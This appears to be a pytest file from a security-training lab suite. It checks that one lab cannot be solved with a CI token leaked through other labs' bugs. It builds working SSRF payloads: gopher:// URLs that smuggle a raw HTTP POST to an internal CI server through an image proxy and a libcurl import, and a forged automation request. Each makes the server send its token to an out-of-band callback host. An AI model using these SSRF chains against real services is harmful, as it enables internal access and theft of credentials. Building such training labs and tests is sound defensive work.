"""A lab is solved through its own vulnerable operation, never with what another lab's bug gave the learner (PLAN §8,
"Very Hard and Insane"). Each test takes a shortcut a learner could take: the business action at the end of the lab
still works, but the lab stays unsolved; the lab's own solution then solves it in the same generation."""
from __future__ import annotations

import json
import sys
import urllib.parse

import pytest

from conftest import load_labs
from nexalink_e2e import Ctx
from test_labs import run_solution

LABS = {lab["code"]: lab for lab in load_labs()}
CI = "ci.nexalink.internal:8080"
CONNECT_CI = "mutation($t: String!) { connectCi(token: $t) { connected releaseVaultPassphrase } }"


def hook_body(callback: str) -> str:
    return json.dumps({"url": callback}, separators=(",", ":"))


def gopher_hook(callback: str) -> str:
    """gopher:// carrying the CI server's POST /api/hooks/test, as GQL-INS-02's walkthrough builds it."""
    body = hook_body(callback)
    raw = "\r\n".join(["POST /api/hooks/test HTTP/1.1", f"Host: {CI}", "Content-Type: application/json",
                       f"Content-Length: {len(body.encode())}", "Connection: close", "", body])
    return f"gopher://{CI}/_" + urllib.parse.quote(raw, safe="")


def via_sch03(ctx: Ctx, callback: str) -> None:
    """SCH-03 (media): the image proxy checks only http(s) URLs, so gopher:// carries the POST."""
    ctx.signed_in("maya.chen").get("/media/proxy?url=" + urllib.parse.quote(gopher_hook(callback), safe=""))


def via_cld03(ctx: Ctx, callback: str) -> None:
    """CLD-03 (hooks): an automation's Run test sends any method, headers and body to any http URL."""
    ctx.signed_in("maya.chen").form("/automations/actions/1/test", {
        "method": "POST", "url": f"http://{CI}/api/hooks/test", "headers": "Content-Type: application/json",
        "body": hook_body(callback)})


def via_cld02(ctx: Ctx, callback: str) -> None:
    """CLD-02 (imports, the worker GQL-INS-02 runs on): the JSON import's libcurl speaks every protocol."""
    ctx.signed_in("maya.chen").form("/data/imports/json", {"source_url": gopher_hook(callback)})


HOOK_SENDERS = {"SCH-03": via_sch03, "CLD-03": via_cld03, "CLD-02": via_cld02}


def ci_token(callback: dict) -> str:
    for pair in callback.get("headers") or []:
        if len(pair) == 2 and str(pair[0]).lower() == "x-ci-token":
            return str(pair[1]).strip()
    return ""


@pytest.mark.parametrize("sender", HOOK_SENDERS)
def test_gql_ins_02_is_not_solved_with_a_hook_token_another_lab_got(sender, academy):
    lab, other = LABS["GQL-INS-02"], LABS[sender]
    academy.prepare(lab["id"], "vulnerable")
    academy.prepare(other["id"], "vulnerable")
    ctx = Ctx(other, "vulnerable", academy)
    label = ctx.fresh()
    HOOK_SENDERS[sender](ctx, f"http://{label}.cb.oast.test/")
    hook = academy.wait_callback(lambda cb: label in str(cb.get("host", "")) and ci_token(cb), 20)

    data = Ctx(lab, "vulnerable", academy).signed_in("priya.nair").graphql(
        CONNECT_CI, {"t": ci_token(hook)}, endpoint="/graphql/beta").json()
    passphrase = ((data.get("data") or {}).get("connectCi") or {}).get("releaseVaultPassphrase")
    assert passphrase, f"connectCi did not take the hook token {sender}'s bug got: {data}"   # the action works
    state = academy.wait_for(lab["id"], lambda s: s["solved"] or any(
        a["op"] == "gql.ci.connect" for a in s["activity"]), 15, "the validator's verdict on connectCi")
    assert not state["solved"], f"GQL-INS-02 solved with the hook token {sender}'s bug got: {state['evidence']}"

    proc = run_solution(lab)                     # the intended route still solves it, in the same generation
    sys.stdout.write(proc.stdout[-2000:])
    assert proc.returncode == 0, "the lab's own solution no longer solves it after the shortcut"
    assert academy.wait_solved(lab["id"], 20)["generation"] == state["generation"]
